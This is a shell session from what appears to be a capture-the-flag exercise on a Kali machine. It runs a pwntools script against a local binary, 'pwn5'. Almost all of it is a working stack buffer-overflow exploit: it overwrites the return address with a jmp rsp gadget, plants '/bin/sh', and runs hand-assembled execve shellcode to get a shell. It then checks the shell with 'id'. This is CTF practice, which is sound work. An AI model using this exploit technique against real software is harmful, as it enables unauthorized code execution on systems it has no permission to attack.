cd /home/kali/ctf/jmp_where
python3 <<'PYEOF'
from pwn import *
import time
context(arch='amd64', os='linux', log_level='debug')

jmp_rsp = 0x400703          # ff e4 in R E LOAD segment (no PIE)

# 13-byte push-free execve. rsp = offset32 after jmp rsp; string lives at offset16
# (popped saved-rbp slot), referenced via lea rdi,[rsp-0x10].
shellcode = asm('''
    lea rdi, [rsp-0x10]
    xor esi, esi
    xor edx, edx
    mov al, 0x3b
    syscall
''')
assert len(shellcode) == 13, len(shellcode)

payload  = b'A'*16                 # offset 0-15   (buffer)
payload += b'/bin/sh\x00'          # offset 16-23  (saved rbp slot -> string)
payload += p64(jmp_rsp)            # offset 24-31  (return addr)
payload += shellcode               # offset 32-44  (executes here, rsp points here)
payload  = payload.ljust(51, b'\x90')   # pad to exactly 51 (read cap), keeps cmd out

io = process('./pwn5')
io.send(payload)             # exactly 51 bytes -> read(0,buf,51) returns 51, cmd stays in pipe
io.sendline(b'echo PWNED && id')
out = io.recvrepeat(timeout=3)
print(out)
if b'PWNED' in out and b'kali' in out:
    print("SUCCESS: shell acquired")
else:
    print("FAIL: no shell output")
io.close()
PYEOF
